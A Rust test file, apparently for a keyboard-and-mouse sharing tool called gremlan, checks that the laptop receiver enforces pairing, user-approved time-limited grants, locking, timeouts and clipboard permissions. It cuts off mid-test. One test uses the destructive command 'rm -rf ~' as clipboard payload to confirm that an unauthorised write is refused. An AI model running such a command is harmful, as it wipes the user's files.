//! End-to-end tests of the laptop side (`src/receiver.rs`) over real TCP on this machine, driven
//! by the real PC side (`src/controller.rs`), with a recording injector instead of uinput. These
//! check docs/THREAT_MODEL.md's promises where they are made: on the receiver.

use std::net::{SocketAddr, TcpListener};
use std::sync::atomic::{AtomicBool, AtomicU32, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use gremlan::controller::{self, Granted};
use gremlan::receiver::{
    self, GrantPrompt, Indicator, Injector, LockState, Receiver, Stop, Stopped,
};
use gremlan::settings::DEFAULT_EXTEND_WINDOW;
use gremlan_clipboard::{Clipboard, Copied};
use gremlan_proto::{Control, Edge, Event, Message, NoClipboard, State};
use gremlan_trust::{Capabilities, Capability, DeviceKey, TrustStore};

#[derive(Debug, Clone, PartialEq)]
enum Record {
    Inject(Event),
    ReleaseAll,
}

#[derive(Clone, Default)]
struct Recorder(Arc<Mutex<Vec<Record>>>);

impl Recorder {
    fn injected(&self) -> Vec<Event> {
        let records = self.0.lock().unwrap();
        records
            .iter()
            .filter_map(|r| match r {
                Record::Inject(e) => Some(*e),
                Record::ReleaseAll => None,
            })
            .collect()
    }
    fn releases(&self) -> usize {
        let records = self.0.lock().unwrap();
        records.iter().filter(|r| **r == Record::ReleaseAll).count()
    }
    fn is_empty(&self) -> bool {
        self.0.lock().unwrap().is_empty()
    }
}

impl Injector for Recorder {
    fn inject(&mut self, event: Event) -> Result<(), String> {
        self.0.lock().unwrap().push(Record::Inject(event));
        Ok(())
    }
    fn release_all(&mut self) -> Result<(), String> {
        self.0.lock().unwrap().push(Record::ReleaseAll);
        Ok(())
    }
}

/// What the laptop's user answers when asked to extend a grant that ran out (D-58).
#[derive(Debug, Clone, Copy)]
enum Extend {
    Yes(Duration),
    /// yes, but only after this long
    LateYes(Duration),
    No,
    /// never answers: waits until the question is no longer wanted
    Wait,
}

#[derive(Clone)]
struct ExtendAnswers {
    answer: Arc<Mutex<Extend>>,
    asked: Arc<AtomicU32>,
    withdrawn: Arc<AtomicU32>,
}

impl Default for ExtendAnswers {
    fn default() -> Self {
        Self {
            answer: Arc::new(Mutex::new(Extend::No)),
            asked: Arc::default(),
            withdrawn: Arc::default(),
        }
    }
}

impl ExtendAnswers {
    fn will(&self, answer: Extend) {
        *self.answer.lock().unwrap() = answer;
    }
}

/// The answer to "another device asks while one controls" (D-61), asked with a code: like the
/// plain question, unless held or refused.
#[derive(Clone, Default)]
struct GuardedAnswers {
    hold: Arc<AtomicBool>,
    refuse: Arc<AtomicBool>,
    asked: Arc<AtomicU32>,
}

impl GuardedAnswers {
    /// Keep the question up until `release` (or until it is no longer wanted).
    fn hold(&self) {
        self.hold.store(true, Ordering::SeqCst);
    }
    fn release(&self) {
        self.hold.store(false, Ordering::SeqCst);
    }
    fn refuse(&self) {
        self.refuse.store(true, Ordering::SeqCst);
    }
}

struct Answer(
    Option<Duration>,
    Arc<AtomicU32>,
    ExtendAnswers,
    GuardedAnswers,
);
impl GrantPrompt for Answer {
    fn ask(&self, _device_name: &str) -> Option<Duration> {
        self.1.fetch_add(1, Ordering::SeqCst);
        self.0
    }
    fn ask_guarded(&self, _device_name: &str, still_wanted: &dyn Fn() -> bool) -> Option<Duration> {
        self.3.asked.fetch_add(1, Ordering::SeqCst);
        while self.3.hold.load(Ordering::SeqCst) {
            if !still_wanted() {
                return None;
            }
            std::thread::sleep(Duration::from_millis(5));
        }
        if self.3.refuse.load(Ordering::SeqCst) {
            return None;
        }
        self.0
    }
    fn ask_extend(&self, _device_name: &str, still_wanted: &dyn Fn() -> bool) -> Option<Duration> {
        self.2.asked.fetch_add(1, Ordering::SeqCst);
        let answer = *self.2.answer.lock().unwrap();
        match answer {
            Extend::Yes(duration) => Some(duration),
            Extend::LateYes(after) => {
                std::thread::sleep(after);
                Some(HOUR)
            }
            Extend::No => None,
            Extend::Wait => {
                while still_wanted() {
                    std::thread::sleep(Duration::from_millis(5));
                }
                self.2.withdrawn.fetch_add(1, Ordering::SeqCst);
                None
            }
        }
    }
}

struct Lock(Arc<AtomicBool>);
impl LockState for Lock {
    fn is_locked(&self) -> bool {
        self.0.load(Ordering::SeqCst)
    }
}

/// A clipboard in memory: what it holds, and every text written to it.
/// `during_read` runs inside every read, to change the world while the clipboard is read (the
/// portal's read can take up to 2 s).
#[allow(clippy::type_complexity)]
struct FakeClipboard(
    Arc<Mutex<(Copied, Vec<String>)>>,
    Arc<Mutex<Option<Box<dyn Fn() + Send>>>>,
);
impl FakeClipboard {
    fn holding(copied: Copied) -> Self {
        Self(Arc::new(Mutex::new((copied, Vec::new()))), Arc::default())
    }
    fn written(&self) -> Vec<String> {
        self.0.lock().unwrap().1.clone()
    }
    fn during_read(&self, action: impl Fn() + Send + 'static) {
        *self.1.lock().unwrap() = Some(Box::new(action));
    }
}
impl Clone for FakeClipboard {
    fn clone(&self) -> Self {
        Self(Arc::clone(&self.0), Arc::clone(&self.1))
    }
}
impl Default for FakeClipboard {
    fn default() -> Self {
        Self::holding(Copied::default())
    }
}
impl Clipboard for FakeClipboard {
    fn read(&mut self) -> Result<Copied, String> {
        if let Some(action) = self.1.lock().unwrap().as_ref() {
            action();
        }
        Ok(self.0.lock().unwrap().0.clone())
    }
    fn write(&mut self, text: &str) -> Result<(), String> {
        self.0.lock().unwrap().1.push(text.to_owned());
        Ok(())
    }
}

#[allow(clippy::type_complexity)]
#[derive(Clone, Default)]
struct Shown(
    Arc<Mutex<Vec<Option<String>>>>,
    Arc<Mutex<Vec<(String, Duration)>>>,
);
impl Shown {
    fn last(&self) -> Option<Option<String>> {
        self.0.lock().unwrap().last().cloned()
    }
    fn warnings(&self) -> Vec<(String, Duration)> {
        self.1.lock().unwrap().clone()
    }
}
impl Indicator for Shown {
    fn show(&mut self, controller: Option<&str>) {
        self.0.lock().unwrap().push(controller.map(str::to_owned));
    }
    fn warn(&mut self, controller: &str, left: Duration) {
        self.1.lock().unwrap().push((controller.to_owned(), left));
    }
}

struct Laptop {
    receiver: Arc<Receiver>,
    address: SocketAddr,
    recorder: Recorder,
    asked: Arc<AtomicU32>,
    locked: Arc<AtomicBool>,
    shown: Shown,
    clipboard: FakeClipboard,
    extend: ExtendAnswers,
    guarded: GuardedAnswers,
    /// why `serve_until` returned, once it has (D-62)
    stopped: Arc<Mutex<Option<Stopped>>>,
}

struct Pc {
    key: DeviceKey,
    store: TrustStore,
}

const HOUR: Duration = Duration::from_secs(3600);
const ENTER: Event = Event::Enter { edge: Edge::Left };
const KEY_A: Event = Event::Key {
    key: 30,
    state: State::Pressed,
};
const MOVE: Event = Event::Motion { dx: 5.0, dy: 0.0 };

fn input_only() -> Capabilities {
    Capabilities::none().with(Capability::Input)
}

/// A PC that pinned `laptop`'s key.
fn pc_pinning(laptop: &DeviceKey) -> Pc {
    let mut store = TrustStore::new();
    store
        .pair(laptop.public(), "laptop-a", Capabilities::none())
        .unwrap();
    Pc {
        key: DeviceKey::generate().unwrap(),
        store,
    }
}

/// A laptop paired with one PC (with `capabilities`) whose user answers `answer`, and that PC.
fn setup(capabilities: Capabilities, answer: Option<Duration>) -> (Laptop, Pc) {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", capabilities).unwrap();
    (start_laptop(laptop_key, store, answer), pc)
}

/// The pause after a "no" in these tests (D-53), so tests that are refused can be quick.
const TEST_REFUSAL_PAUSE: Duration = Duration::from_millis(400);

fn start_laptop(key: DeviceKey, store: TrustStore, answer: Option<Duration>) -> Laptop {
    start_laptop_with_edge(key, store, answer, Vec::new())
}

fn start_laptop_with_edge(
    key: DeviceKey,
    store: TrustStore,
    answer: Option<Duration>,
    edge_keys: Vec<u16>,
) -> Laptop {
    start_laptop_with(
        key,
        store,
        answer,
        edge_keys,
        FakeClipboard::default(),
        false,
    )
}

fn start_laptop_with(
    key: DeviceKey,
    store: TrustStore,
    answer: Option<Duration>,
    edge_keys: Vec<u16>,
    clipboard: FakeClipboard,
    clipboard_auto: bool,
) -> Laptop {
    start_laptop_full(
        key,
        store,
        answer,
        edge_keys,
        clipboard,
        clipboard_auto,
        DEFAULT_EXTEND_WINDOW,
        None,
    )
}

#[allow(clippy::too_many_arguments)] // a test builder; each caller sets a few
fn start_laptop_full(
    key: DeviceKey,
    store: TrustStore,
    answer: Option<Duration>,
    edge_keys: Vec<u16>,
    clipboard: FakeClipboard,
    clipboard_auto: bool,
    extend_window: Duration,
    stop: Option<Stop>,
) -> Laptop {
    let extend = ExtendAnswers::default();
    let guarded = GuardedAnswers::default();
    let recorder = Recorder::default();
    let asked = Arc::new(AtomicU32::new(0));
    let locked = Arc::new(AtomicBool::new(false));
    let shown = Shown::default();
    let receiver = Arc::new(
        Receiver::new(
            key,
            store,
            (1920, 1080),
            Box::new(recorder.clone()),
            Box::new(Answer(
                answer,
                Arc::clone(&asked),
                extend.clone(),
                guarded.clone(),
            )),
            Box::new(Lock(Arc::clone(&locked))),
            Box::new(shown.clone()),
        )
        .with_receive_timeout(Duration::from_millis(500))
        .with_refusal_pause(TEST_REFUSAL_PAUSE)
        .with_extend_window(extend_window)
        .with_guarded_wait(Duration::from_millis(600))
        .with_edge_keys(edge_keys)
        .with_clipboard(
            Box::new(clipboard.clone()),
            clipboard_auto,
            vec!["keepass.exe".into()],
        ),
    );
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let address = listener.local_addr().unwrap();
    let serving = Arc::clone(&receiver);
    let stopped = Arc::new(Mutex::new(None));
    match stop {
        None => drop(std::thread::spawn(move || serving.serve(listener))),
        Some(stop) => {
            let stopped = Arc::clone(&stopped);
            std::thread::spawn(move || {
                let why = serving.serve_until(listener, stop).unwrap();
                *stopped.lock().unwrap() = Some(why);
            });
        }
    }
    Laptop {
        receiver,
        address,
        recorder,
        asked,
        locked,
        shown,
        clipboard,
        extend,
        guarded,
        stopped,
    }
}

fn connect(laptop: &Laptop, pc: &Pc) -> Result<Granted, String> {
    controller::request_control(laptop.address, &pc.key, &pc.store)
}

fn send(granted: &mut Granted, message: Message) {
    granted.writer.send(&message.encode().unwrap()).unwrap();
}

fn send_input(granted: &mut Granted, event: Event) {
    send(granted, Message::Input(event));
}

fn wait_until(what: &str, condition: impl Fn() -> bool) {
    let deadline = Instant::now() + Duration::from_secs(3);
    while !condition() {
        assert!(Instant::now() < deadline, "timed out waiting for: {what}");
        std::thread::sleep(Duration::from_millis(10));
    }
}

/// Time for the receiver to act on anything already sent, before a "nothing happened" check.
fn settle() {
    std::thread::sleep(Duration::from_millis(150));
}

fn next_control(granted: &mut Granted) -> Control {
    match Message::decode(&granted.reader.receive().unwrap()).unwrap() {
        Message::Control(control) => control,
        other => panic!("expected a control message, got {other:?}"),
    }
}

// ---------------- allowed

#[test]
fn a_granted_pc_that_entered_moves_and_types_on_the_laptop() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    assert_eq!(granted.screen, (1920, 1080));
    assert_eq!(granted.seconds, 3600);
    assert_eq!(granted.laptop_name, "laptop-a");
    send_input(&mut granted, ENTER);
    send_input(&mut granted, MOVE);
    send_input(&mut granted, KEY_A);
    wait_until("move and key", || {
        laptop.recorder.injected() == [MOVE, KEY_A]
    });
    wait_until("indicator", || {
        laptop.shown.last() == Some(Some("PC".into()))
    });
}

/// Each machine decides how its own edges cross (D-32): the PC learns the laptop's choice.
#[test]
fn the_pc_learns_the_laptops_own_edge_keys() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    assert!(connect(&laptop, &pc).unwrap().edge_keys.is_empty(), "auto");

    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", input_only()).unwrap();
    let laptop = start_laptop_with_edge(laptop_key, store, Some(HOUR), vec![29, 42]);
    assert_eq!(connect(&laptop, &pc).unwrap().edge_keys, [29, 42]);
}

// ---------------- refused before any input

#[test]
fn an_unpaired_pc_cannot_connect() {
    let laptop_key = DeviceKey::generate().unwrap();
    let stranger = pc_pinning(&laptop_key); // it knows the laptop; the laptop doesn't know it
    let laptop = start_laptop(laptop_key, TrustStore::new(), Some(HOUR));
    // Cut off at the handshake (rule 1), not later by the gate: the laptop never even sends its
    // screen size, so the PC's first read fails instead of reaching "refused input".
    let error = connect(&laptop, &stranger).err().unwrap();
    assert!(
        !error.contains("refused"),
        "got past the handshake: {error}"
    );
    assert!(!error.contains("screen"), "got past the handshake: {error}");
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 0);
    assert!(laptop.recorder.is_empty());
}

#[test]
fn a_pc_paired_without_input_is_refused_without_asking_the_user() {
    let (laptop, pc) = setup(
        Capabilities::none().with(Capability::ClipboardIn),
        Some(HOUR),
    );
    let error = connect(&laptop, &pc).err().unwrap();
    assert!(error.contains("refused"), "{error}");
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 0);
}

#[test]
fn when_the_user_says_no_nothing_is_injected() {
    let (laptop, pc) = setup(input_only(), None);
    assert!(connect(&laptop, &pc).is_err());
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 1);
    assert!(laptop.recorder.is_empty());
}

#[test]
fn the_pc_refuses_a_laptop_whose_key_it_did_not_pin() {
    let (laptop, mut pc) = setup(input_only(), Some(HOUR));
    pc.store = TrustStore::new();
    assert!(connect(&laptop, &pc).is_err());
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 0);
}

// ---------------- the gate, end to end

#[test]
fn input_before_enter_is_not_injected() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, KEY_A);
    send_input(&mut granted, MOVE);
    settle();
    assert!(laptop.recorder.injected().is_empty());
}

#[test]
fn locking_releases_keys_and_nothing_is_injected_while_locked() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    laptop.locked.store(true, Ordering::SeqCst);
    laptop.receiver.tick(Instant::now());
    assert_eq!(laptop.recorder.releases(), 1);
    send_input(&mut granted, MOVE);
    settle();
    assert_eq!(laptop.recorder.injected(), [KEY_A]);
}

/// D-58: at expiry input comes back to the laptop at once; the PC hears `Extending` (take input
/// back), and after the user's "no", `Ended`.
#[test]
fn an_expired_grant_releases_keys_and_tells_the_pc() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    laptop.receiver.tick(Instant::now() + HOUR);
    assert_eq!(laptop.recorder.releases(), 1);
    assert_eq!(laptop.shown.last(), Some(None));
    assert_eq!(next_control(&mut granted), Control::Extending);
    assert_eq!(next_control(&mut granted), Control::Ended);
    assert_eq!(laptop.extend.asked.load(Ordering::SeqCst), 1);
    send_input(&mut granted, MOVE);
    settle();
    assert_eq!(laptop.recorder.injected(), [KEY_A]);
}

/// Crossing back to the PC (`Leave`) gives up control for now, not the grant: the PC must be able
/// to cross again. Found on the first real run, when returning ended the whole session.
#[test]
fn leaving_keeps_the_grant_and_the_pc_can_enter_again() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, MOVE);
    send_input(&mut granted, Event::Leave);
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("move, leave, key", || {
        laptop.recorder.injected() == [MOVE, Event::Leave, KEY_A]
    });
    // Asking again gets an answer, and nothing came before it: no `Ended` was sent on `Leave`.
    send(&mut granted, Message::Control(Control::RequestInput));
    assert_eq!(
        next_control(&mut granted),
        Control::Granted { seconds: 3600 }
    );
}

/// The other half: a grant that expires while the PC is back on its own screen must still be
/// reported, or the PC would cross later and swallow input that the laptop refuses.
#[test]
fn a_grant_expiring_after_leave_still_tells_the_pc() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    wait_until("leave", || laptop.recorder.injected() == [Event::Leave]);
    // Nothing waiting yet (so the `Ended` below can only come from the expiry).
    send(&mut granted, Message::Control(Control::RequestInput));
    assert_eq!(
        next_control(&mut granted),
        Control::Granted { seconds: 3600 }
    );
    laptop.receiver.tick(Instant::now() + 2 * HOUR);
    // D-58: told at once, then `Ended` after the user's "no".
    assert_eq!(next_control(&mut granted), Control::Extending);
    assert_eq!(next_control(&mut granted), Control::Ended);
}

/// What the PC's kill switch relies on (D-34): closing the connection ends the laptop's session
/// and drops the grant, so connecting again asks the laptop's user again.
#[test]
fn closing_the_connection_drops_the_grant_so_the_user_is_asked_again() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    drop(granted);
    wait_until("keys released", || laptop.recorder.releases() == 1);
    wait_until("indicator cleared", || laptop.shown.last() == Some(None));
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 1);
    connect(&laptop, &pc).unwrap();
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 2);
}

#[test]
fn a_dropped_connection_releases_held_keys() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    drop(granted);
    wait_until("released", || laptop.recorder.releases() == 1);
}

#[test]
fn a_silent_pc_is_ended_after_the_timeout_and_keys_released() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    // The network goes quiet without the socket closing.
    wait_until("released after silence", || laptop.recorder.releases() == 1);
    drop(granted);
}

/// The desktop's dialog may wait longer than the laptop's limit for a silent session.
#[test]
fn a_session_stays_open_while_capture_waits_for_the_dialog() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    let every = Duration::from_millis(100);
    let answered = controller::keep_alive_while(&mut granted.writer, every, || {
        std::thread::sleep(Duration::from_millis(1500)); // the limit here is 500 ms
        "allowed"
    });
    assert_eq!(answered, "allowed");
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
}

#[test]
fn keep_alives_keep_a_quiet_session_open() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    for _ in 0..8 {
        std::thread::sleep(Duration::from_millis(100));
        send(&mut granted, Message::Control(Control::KeepAlive));
    }
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    assert_eq!(laptop.recorder.releases(), 0);
}

#[test]
fn a_message_only_the_laptop_may_send_ends_the_session() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send(
        &mut granted,
        Message::Control(Control::Granted { seconds: 60 }),
    );
    // The laptop ends control (telling the PC) and closes the connection.
    assert_eq!(next_control(&mut granted), Control::Ended);
    assert!(granted.reader.receive().is_err());
    let _ = granted
        .writer
        .send(&Message::Input(KEY_A).encode().unwrap());
    settle();
    assert!(laptop.recorder.injected().is_empty());
}

#[test]
fn a_second_granted_pc_ends_the_first_ones_control() {
    let laptop_key = DeviceKey::generate().unwrap();
    let first_pc = pc_pinning(&laptop_key);
    let second_pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store
        .pair(first_pc.key.public(), "PC", input_only())
        .unwrap();
    store
        .pair(second_pc.key.public(), "other PC", input_only())
        .unwrap();
    let laptop = start_laptop(laptop_key, store, Some(HOUR));

    let mut first = connect(&laptop, &first_pc).unwrap();
    send_input(&mut first, ENTER);
    send_input(&mut first, KEY_A);
    wait_until("first types", || laptop.recorder.injected() == [KEY_A]);

    let mut second = connect(&laptop, &second_pc).unwrap();
    // D-61: asked with a code while the first controls; the first's input paused meanwhile
    assert_eq!(laptop.guarded.asked.load(Ordering::SeqCst), 1);
    assert_eq!(next_control(&mut first), Control::Asking);
    assert_eq!(next_control(&mut first), Control::Ended);
    // released when the question started, and again when control passed
    wait_until("first's keys released", || laptop.recorder.releases() >= 1);
    send_input(&mut first, MOVE);
    send_input(&mut second, ENTER);
    send_input(&mut second, MOVE);
    wait_until("second moves", || laptop.recorder.injected().len() == 2);
    assert_eq!(laptop.recorder.injected(), [KEY_A, MOVE]);
    assert_eq!(laptop.shown.last(), Some(Some("other PC".into())));
}

// ---------------- clipboard (D-36), the laptop's side

fn clipboard_setup(capabilities: Capabilities, holds: &str, auto: bool) -> (Laptop, Pc) {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", capabilities).unwrap();
    let clipboard = FakeClipboard::holding(Copied {
        text: Some(holds.into()),
        ..Copied::default()
    });
    let laptop = start_laptop_with(laptop_key, store, Some(HOUR), Vec::new(), clipboard, auto);
    (laptop, pc)
}

fn with(capabilities: &[Capability]) -> Capabilities {
    capabilities
        .iter()
        .fold(Capabilities::none(), |all, c| all.with(*c))
}

fn send_clipboard(granted: &mut Granted, text: &str) {
    for control in gremlan_clipboard::pieces(text) {
        send(granted, Message::Control(control));
    }
}

/// The next clipboard answer: the whole text, or why there is none.
fn next_clipboard(granted: &mut Granted) -> Result<String, NoClipboard> {
    let mut assembler = gremlan_clipboard::Assembler::new();
    loop {
        match next_control(granted) {
            Control::ClipboardStart { length } => assembler.start(length).unwrap(),
            Control::ClipboardData { bytes } => {
                if let Some(text) = assembler.data(&bytes, Instant::now()).unwrap() {
                    return Ok(text);
                }
            }
            Control::NoClipboard { reason } => return Err(reason),
            other => panic!("expected clipboard, got {other:?}"),
        }
    }
}

/// Proves nothing is waiting for the PC: the answer to a fresh request comes first.
fn nothing_waiting(granted: &mut Granted) {
    send(granted, Message::Control(Control::RequestInput));
    assert_eq!(next_control(granted), Control::Granted { seconds: 3600 });
}

#[test]
fn a_pc_with_clipboard_in_writes_the_laptops_clipboard() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardIn]),
        "",
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    let long = "লেখা ".repeat(4_000); // 52 KB: several pieces
    send_clipboard(&mut granted, &long);
    wait_until("written", || laptop.clipboard.written() == [long.clone()]);
    nothing_waiting(&mut granted);
}

#[test]
fn a_pc_without_clipboard_in_cannot_write_it() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardOut]),
        "",
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send_clipboard(&mut granted, "rm -rf ~");
    assert_eq!(next_clipboard(&mut granted), Err(NoClipboard::NotAllowed));
    assert!(laptop.clipboard.written().is_empty());
}

#[test]
fn a_granted_pc_with_clipboard_out_gets_the_laptops_clipboard() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardOut]),
        "from the laptop",
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send(&mut granted, Message::Control(Control::ClipboardRequest));
    assert_eq!(next_clipboard(&mut granted), Ok("from the laptop".into()));
}

#[test]
fn a_pc_without_clipboard_out_cannot_read_it_even_while_in_control() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardIn]),
        "secret plans",
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send(&mut granted, Message::Control(Control::ClipboardRequest));
    assert_eq!(next_clipboard(&mut granted), Err(NoClipboard::NotAllowed));
}

#[test]
fn a_pc_without_the_input_grant_cannot_ask_for_the_clipboard() {
    // clipboard-out but the user said no to control: the PC may not read the clipboard unseen.
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store
        .pair(
            pc.key.public(),
            "PC",
            with(&[Capability::Input, Capability::ClipboardOut]),
        )
        .unwrap();
    let clipboard = FakeClipboard::holding(Copied {
        text: Some("secret plans".into()),
        ..Copied::default()
    });
    let laptop = start_laptop_with(laptop_key, store, None, Vec::new(), clipboard, false);
    let stream = std::net::TcpStream::connect(laptop.address).unwrap();
    let channel =
        gremlan_trust::Channel::connect(stream, &pc.key, |peer| pc.store.is_paired(peer)).unwrap();
    let (mut reader, mut writer) = channel.split().unwrap();
    let mut read = || match Message::decode(&reader.receive().unwrap()).unwrap() {
        Message::Control(control) => control,
        other => panic!("{other:?}"),
    };
    assert!(matches!(read(), Control::Screen { .. }));
    assert!(matches!(read(), Control::EdgeKeys { .. }));
    let request = Message::Control(Control::ClipboardRequest)
        .encode()
        .unwrap();
    writer.send(&request).unwrap();
    assert_eq!(
        read(),
        Control::NoClipboard {
            reason: NoClipboard::NotAllowed
        }
    );
}

#[test]
fn a_locked_laptop_neither_gives_nor_takes_its_clipboard() {
    let all = with(&[
        Capability::Input,
        Capability::ClipboardIn,
        Capability::ClipboardOut,
    ]);
    let (laptop, pc) = clipboard_setup(all, "from the laptop", false);
    let mut granted = connect(&laptop, &pc).unwrap();
    laptop.locked.store(true, Ordering::SeqCst);
    send(&mut granted, Message::Control(Control::ClipboardRequest));
    assert_eq!(next_clipboard(&mut granted), Err(NoClipboard::Locked));
    send_clipboard(&mut granted, "typed while locked");
    assert_eq!(next_clipboard(&mut granted), Err(NoClipboard::Locked));
    assert!(laptop.clipboard.written().is_empty());
}

#[test]
fn a_secret_or_ignored_apps_clipboard_is_never_sent() {
    let all = with(&[Capability::Input, Capability::ClipboardOut]);
    for copied in [
        Copied {
            text: Some("hunter2".into()),
            sensitive: true,
            app: None,
        },
        Copied {
            text: Some("hunter2".into()),
            sensitive: false,
            app: Some("KeePass.exe".into()),
        },
    ] {
        let laptop_key = DeviceKey::generate().unwrap();
        let pc = pc_pinning(&laptop_key);
        let mut store = TrustStore::new();
        store.pair(pc.key.public(), "PC", all).unwrap();
        let laptop = start_laptop_with(
            laptop_key,
            store,
            Some(HOUR),
            Vec::new(),
            FakeClipboard::holding(copied),
            false,
        );
        let mut granted = connect(&laptop, &pc).unwrap();
        send(&mut granted, Message::Control(Control::ClipboardRequest));
        assert_eq!(next_clipboard(&mut granted), Err(NoClipboard::Sensitive));
    }
}

#[test]
fn in_auto_mode_crossing_back_brings_the_laptops_clipboard() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardOut]),
        "copied on the laptop",
        true,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    assert_eq!(
        next_clipboard(&mut granted),
        Ok("copied on the laptop".into())
    );
}

#[test]
fn in_manual_mode_crossing_back_sends_nothing() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardOut]),
        "copied on the laptop",
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    wait_until("leave", || laptop.recorder.injected() == [Event::Leave]);
    nothing_waiting(&mut granted);
}

#[test]
fn in_auto_mode_without_clipboard_out_crossing_back_sends_nothing() {
    let (laptop, pc) = clipboard_setup(with(&[Capability::Input]), "copied on the laptop", true);
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    wait_until("leave", || laptop.recorder.injected() == [Event::Leave]);
    nothing_waiting(&mut granted);
}

#[test]
fn the_terminals_send_reaches_only_devices_allowed_to_receive() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardOut]),
        "typed send",
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    let lines = laptop.receiver.send_clipboard_to_all();
    assert_eq!(lines.len(), 1, "{lines:?}");
    assert_eq!(next_clipboard(&mut granted), Ok("typed send".into()));

    let (laptop, pc) = clipboard_setup(with(&[Capability::Input]), "typed send", false);
    let mut granted = connect(&laptop, &pc).unwrap();
    let lines = laptop.receiver.send_clipboard_to_all();
    assert!(lines[0].contains("no connected device"), "{lines:?}");
    nothing_waiting(&mut granted);
}

#[test]
fn broken_clipboard_pieces_end_the_session() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardIn]),
        "",
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send(
        &mut granted,
        Message::Control(Control::ClipboardData {
            bytes: b"no start".to_vec(),
        }),
    );
    // The grant ends with the session (so the PC hears `Ended`), then the connection closes.
    assert_eq!(next_control(&mut granted), Control::Ended);
    assert!(
        granted.reader.receive().is_err(),
        "the session should have ended"
    );
    assert!(laptop.clipboard.written().is_empty());
}

// ---------------- from the 2026-12-16 review (reviews/puku-*.md, copilot.md)

/// Puku C-1 / F2: a PC that stops reading must not freeze the laptop. Before the fix the laptop
/// wrote its answers while holding its one state lock, with no write timeout, so a full socket
/// held the lock forever: no other PC could connect, and grants stopped expiring.
#[test]
fn a_pc_that_stops_reading_does_not_freeze_the_laptop() {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
